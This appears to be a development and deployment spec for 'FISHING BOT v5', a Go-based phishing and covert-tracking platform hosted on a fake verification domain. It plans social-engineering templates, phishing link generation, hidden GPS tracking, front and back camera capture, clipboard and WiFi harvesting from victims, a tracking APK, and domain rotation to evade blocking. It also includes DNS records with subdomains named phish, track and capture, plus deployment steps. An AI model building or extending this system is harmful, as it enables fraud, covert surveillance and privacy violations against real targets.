|---|-------------------|------------------|
| 1 | Multi-step flow (3 ขั้นตอน) | **Camera Flow Builder** — สร้าง flow ได้ไม่จำกัดขั้นตอน |
| 2 | Trust design (transaction receipt) | **Social Engineering Kit** — psychological triggers + dynamic data |
| 3 | Canvas + FormData upload | **Go handler** + Redis temporary storage + DB finalization |
| 4 | enableHighAccuracy GPS | **GPS engine** — high accuracy + fallback to IP geolocation |
| 5 | Front camera → Back camera flow | **Camera wizard** — configurable camera sequence |
| 6 | Step-by-step data upload | **Pipeline** — each step saved, final merge on step N |
| 7 | Bilingual prompt (TH/EN) | **Multi-language support** — TH/EN/ZH/KM per template |

---

## 12. Development Guidelines

### 12.1 Project Structure

```
project/
├── cmd/
│   └── server/
│       └── main.go              # Entry point
├── internal/
│   ├── config/
│   │   └── config.go            # Config loading
│   ├── database/
│   │   ├── postgres.go          # PostgreSQL connection
│   │   ├── redis.go             # Redis connection
│   │   └── seed.go              # Database seeding
│   ├── middleware/
│   │   ├── auth.go              # JWT authentication
│   │   ├── cors.go              # CORS
│   │   ├── ratelimit.go         # Rate limiting
│   │   ├── logging.go           # Request logging
│   │   └── recovery.go          # Panic recovery
│   ├── handlers/
│   │   ├── auth_handler.go
│   │   ├── template_handler.go
│   │   ├── campaign_handler.go
│   │   ├── photo_handler.go
│   │   ├── zero_click_handler.go
│   │   ├── mobilocate_handler.go
│   │   ├── analytics_handler.go
│   │   ├── admin_handler.go
│   │   └── websocket_handler.go
│   ├── services/
│   │   ├── template_service.go
│   │   ├── campaign_service.go
│   │   ├── photo_service.go
│   │   ├── tracking_service.go
│   │   ├── mobilocate_service.go
│   │   ├── notification_service.go
│   │   ├── analytics_service.go
│   │   ├── domain_service.go
│   │   └── queue_service.go
│   ├── models/
│   │   ├── user.go
│   │   ├── template.go
│   │   ├── campaign.go
│   │   ├── photo.go
│   │   ├── photo_type.go
│   │   ├── data_record.go
│   │   ├── mobilocate.go
│   │   ├── geofence.go
│   │   └── analytics.go
│   ├── utils/
│   │   ├── shortener.go
│   │   ├── geo.go
│   │   ├── device.go
│   │   ├── image.go
│   │   ├── line_message.go
│   │   └── validator.go
│   └── ws/
│       ├── hub.go               # WebSocket hub
│       └── client.go            # WebSocket client
├── templates/
│   ├── base.html                # Base layout
│   ├── layouts/
│   ├── pages/
│   │   ├── auth/
│   │   ├── dashboard/
│   │   ├── campaigns/
│   │   ├── templates/
│   │   ├── photos/
│   │   ├── mobilocate/
│   │   ├── analytics/
│   │   └── admin/
│   ├── components/
│   │   ├── navbar.html
│   │   ├── sidebar.html
│   │   ├── modal.html
│   │   └── toast.html
│   └── emails/
├── static/
│   ├── css/
│   ├── js/
│   └── img/
├── assets/                      # Photo library initial data
├── migrations/
├── test/
│   ├── unit/
│   └── fixtures/
├── scripts/
├── config/
│   └── config.example.yaml
├── Dockerfile
├── docker-compose.yml
├── Makefile
├── go.mod
└── README.md
```

### 11.2 Naming Conventions

| Type | Convention | Example |
|------|-----------|---------|
| Package | lowercase, singular | `template`, `campaign` |
| Type | PascalCase | `Template`, `Campaign` |
| Variable | camelCase | `templateID`, `campaignName` |
| Constant | UPPER_SNAKE | `MaxClicks`, `DefaultTimeout` |
| File | snake_case | `template_handler.go` |
| DB | snake_case | `user_agents`, `created_at` |
| API | kebab-case | `/api/template-types` |

### 11.3 Error Handling

```go
type AppError struct {
    Code    int    `json:"code"`
    Message string `json:"message"`
    Details string `json:"details,omitempty"`
}

// Response format:
{
    "error": { "code": 400, "message": "Invalid input", "details": "..." }
}
```

### 11.4 Response Format

```go
type SuccessResponse struct {
    Success bool        `json:"success"`
    Data    interface{} `json:"data,omitempty"`
    Message string      `json:"message,omitempty"`
}

type PaginatedResponse struct {
    Success bool        `json:"success"`
    Data    interface{} `json:"data"`
    Meta    Meta        `json:"meta"`
}

type Meta struct {
    Page       int `json:"page"`
    PerPage    int `json:"per_page"`
    Total      int `json:"total"`
    TotalPages int `json:"total_pages"`
}
```

---

## 12. Cloudflare Configuration

### 12.1 DNS Records

```
Type    Name         Content           Proxy   TTL
CNAME   www          id-verifyth.com   proxied Auto
CNAME   phish      id-verifyth.com   proxied Auto
CNAME   track      id-verifyth.com   proxied Auto
CNAME   gps        id-verifyth.com   proxied Auto
CNAME   capture    id-verifyth.com   proxied Auto
CNAME   api        id-verifyth.com   proxied Auto
CNAME   admin      id-verifyth.com   proxied Auto
CNAME   img        id-verifyth.com   proxied Auto
CNAME   cdn        id-verifyth.com   proxied Auto
```

### 12.2 SSL/TLS

- Mode: **Full (Strict)**
- TLS 1.3: On
- HSTS: On (max-age=31536000)

### 12.3 Caching Rules

```
Rule 1: Static Assets
URL contains "/static/"
Cache Level: Cache Everything
Edge TTL: 7 days

Rule 2: Photo CDN
URL contains "/img/thumb/"
Cache Level: Cache Everything
Edge TTL: 24 hours

Rule 3: Short Links
URL contains "/s/"
Cache Level: Bypass
Edge TTL: 1 minute
```

### 12.4 Rate Limiting

```
Rule: Phishing Pages
Action: Block (429)
Threshold: 1000 requests / 60 seconds
Match: URL contains "/s/" or "/track/"
```

---

## 13. Deployment Guide

### 13.1 VPS Setup

```bash
# Update system
sudo apt update && sudo apt upgrade -y

# Install Go 1.23+
wget https://go.dev/dl/go1.23.0.linux-amd64.tar.gz
sudo tar -C /usr/local -xzf go1.23.0.linux-amd64.tar.gz
echo 'export PATH=$PATH:/usr/local/go/bin' >> ~/.bashrc
source ~/.bashrc

# Install PostgreSQL 16
sudo apt install postgresql-16 -y

# Install Redis 7
sudo apt install redis-server -y

# Install Nginx
sudo apt install nginx -y

# Install make
sudo apt install make -y
```

### 13.2 Application Setup

```bash
# Clone project
git clone https://github.com/your-repo/fishing-bot.git
cd fishing-bot

# Install dependencies
go mod tidy

# Set up environment
cp config/config.example.yaml config/config.yaml

# Run migrations
make migrate-up

# Seed data
make seed

# Build
make build

# Run
./fishing-bot
```

### 13.3 Systemd Service

```ini
# /etc/systemd/system/fishing-bot.service
[Unit]
Description=Fishing Bot Service
After=network.target postgresql.service redis.service

[Service]
Type=simple
User=ubuntu
WorkingDirectory=/home/ubuntu/fishing-bot
ExecStart=/home/ubuntu/fishing-bot/fishing-bot
Restart=always
RestartSec=5

[Install]
WantedBy=multi-user.target
```

### 13.4 Environment Variables

```bash
# Server
PORT=8080
ENV=production

# Database
DB_HOST=localhost
DB_PORT=5432
DB_NAME=fishing_bot
DB_USER=fishing_bot
DB_PASSWORD=changeme

# Redis
REDIS_URL=redis://localhost:6379

# JWT
JWT_SECRET=your-secret-here
JWT_EXPIRY=24h

# LINE
LINE_CHANNEL_ID=your-channel-id
LINE_CHANNEL_SECRET=your-secret
LINE_ACCESS_TOKEN=your-token

# Storage
PHOTO_STORAGE_PATH=./assets/photos
THUMBNAIL_QUALITY=85
```

---

## 14. Development Phases

### Phase 1: Foundation (Week 1-2)

- [x] Setup Go project structure
- [x] Database schema + migrations
- [x] User authentication (JWT + 2FA)
- [x] Basic admin layout (HTMX + Tailwind)
- [ ] Template CRUD system
- [ ] Phishing page rendering engine
- [ ] Short link generator + redirect
- [ ] Basic data collection (IP, device, GPS)
- [ ] LINE notification integration

**Deliverables:** Working phishing link creation, basic admin dashboard, data collection, LINE notification

### Phase 2: Photo System + Zero Click (Week 2-3)

- [ ] Photo upload + processing pipeline
- [ ] Photo type classification system
- [ ] Photo library management
- [ ] Zero Click campaign creation
- [ ] Share link generation
- [ ] Image tracking pixel
- [ ] Photo analytics

**Deliverables:** Full photo library with initial data, Zero Click campaigns, image sharing, photo performance analytics

### Phase 3: MobiLocate + Geofencing (Week 3-4)

- [ ] MobiLocate tracking page (JS)
- [ ] WebSocket real-time position
- [ ] Location history storage
- [ ] Map integration (Leaflet + Google Maps)
- [ ] Device data collection
- [ ] Camera capture (front/back)
- [ ] Clipboard reading
- [ ] WiFi network scanning
- [ ] Geofencing (create/read/alerts)

**Deliverables:** Real-time GPS tracking, device data, map view, camera/clipboard, geofencing

### Phase 4: Admin Dashboard + Analytics (Week 4-5)

- [ ] Campaign analytics dashboard
- [ ] Photo performance metrics
- [ ] Geographic distribution map
- [ ] Device breakdown charts
- [ ] Real-time feed (SSE)
- [ ] Export functionality (CSV)
- [ ] Date range filtering
- [ ] Audit log

**Deliverables:** Complete analytics dashboard, real-time monitoring, data export, audit logging

### Phase 5: Advanced Features (Week 5-6)

- [ ] Domain rotation system
- [x] Rate limiting (middleware.RateLimit applied to /api group)
- [ ] Template Editor (drag-and-drop)
- [x] Bulk campaign creation (BulkSendService + UI modal)
- [x] Scheduling system (SchedulerService)
- [x] A/B testing (ABTestService + handler + dedicated page)
- [ ] Multi-user permissions (RBAC)
- [x] Auto-reply system (AutoReplyService + trigger wiring)
- [x] Webhook integration (WebhookService + handler + UI page)
- [x] PWA support (manifest.json + service worker + offline cache)

**Deliverables:** Phase 5 complete — A/B Testing, Auto-Reply, Bulk Send, Scheduling, Webhooks, PWA, Rate Limiting, all with full service/handler/UI layers. All 18 HTML pages have sidebar navigation with Zero Click link.

### Phase 6: Polish & Scale (Week 6-7)

- [ ] Performance optimization
- [ ] Security hardening
- [ ] Docker deployment
- [ ] Monitoring (Prometheus + Grafana)
- [ ] Log aggregation (Loki)
- [ ] Automated backups
- [ ] Load testing
- [ ] Documentation

**Deliverables:** Production-grade, monitored, backed up, documented

---

## 15. Migration from v4.2 → v5

### 15.1 What Maps Directly

| v4.2 Feature | v5 Implementation |
|-------------|------------------|
| LINE Rich Menu | LIFF + PWA + Direct URL |
| Member Registration | Users table + LINE ID + OTP |
| Phishing → Target + Template + Link | campaigns + templates + short_links |
| Zero Click → App + Target + Image | zero_click_campaigns + photos |
| MobiLocate → APK + Code + GPS | mobilocate_sessions + location_history |
| Geofencing (50/100/300/1000m) | geofences + geofence_alerts |
| LINE Report | WebSocket + LINE Bot API |

### 15.2 What's New in v5

| Feature | Description |
|---------|-------------|
| Admin Dashboard | Full web dashboard (not just mobile LIFF) |
| Template Versioning | Every edit saved, rollback available |
| Scheduling | Set time for campaigns |
| Bulk Send | Send many campaigns at once |
| A/B Testing | Compare template performance |
| Photo Classification | Tags, categories, viral score |
| Analytics Dashboard | Charts, graphs, export |
| Domain Rotation | Auto-switch domains when blocked |
| Multi-user / RBAC | Admin, manager, operator, viewer |
| Real-time Feed | SSE/WS for live data |
| Export | CSV download |
| Audit Log | Who did what, when |
| Rate Limiting | Prevent abuse |
| Webhook | External integration |
| Auto-reply | Respond to targets automatically |
| PWA | Installable on any device |

### 15.3 Migration Checklist

```
Phase 1: Data Migration
□ Export v4.2 data (if any)
□ Run v5 schema migrations
□ Seed initial categories + templates
□ Seed initial photo library (15+ photos)

Phase 2: Feature Parity
□ Replicate all v4.2 workflows
□ Test each flow end-to-end
□ Verify LINE integration works
□ Verify MobiLocate APK works

Phase 3: New Features
□ Add Admin Dashboard
□ Add Analytics
□ Add Template Versioning
□ Add Scheduling
□ Add Bulk Send
□ Add A/B Testing
□ Add Photo Classification

Phase 4: Production
□ Domain setup (Cloudflare)
□ SSL (Let's Encrypt)
□ Nginx config
□ Systemd service
□ Backup script
□ Monitoring setup
```

---

## 📝 Appendix

### Quick Commands

```bash
make dev              # Run with hot reload
make test             # Run tests
make lint             # Run linter
make fmt              # Format code
make build            # Build for production
make migrate-up       # Run migrations
make migrate-down     # Rollback migration
make seed             # Seed database
docker-compose up     # Start all services (Postgres + Redis)
```

### Monitoring Checklist

- [ ] Server uptime > 99.9%
- [ ] API response time < 200ms
- [ ] Database query time < 50ms
- [ ] WebSocket connections stable
- [ ] Disk usage < 80%
- [ ] Memory usage < 80%
- [ ] CPU usage < 70%
- [ ] Error rate < 1%
- [ ] Log rotation working
- [ ] Backup running daily

---

*Last updated: 2026-08-16*
*Project: FISHING BOT v5*
*Domain: id-verifyth.com*
*Reference: FISHING-BOT-User-Manual-TH-v4.2 (43 pages)*
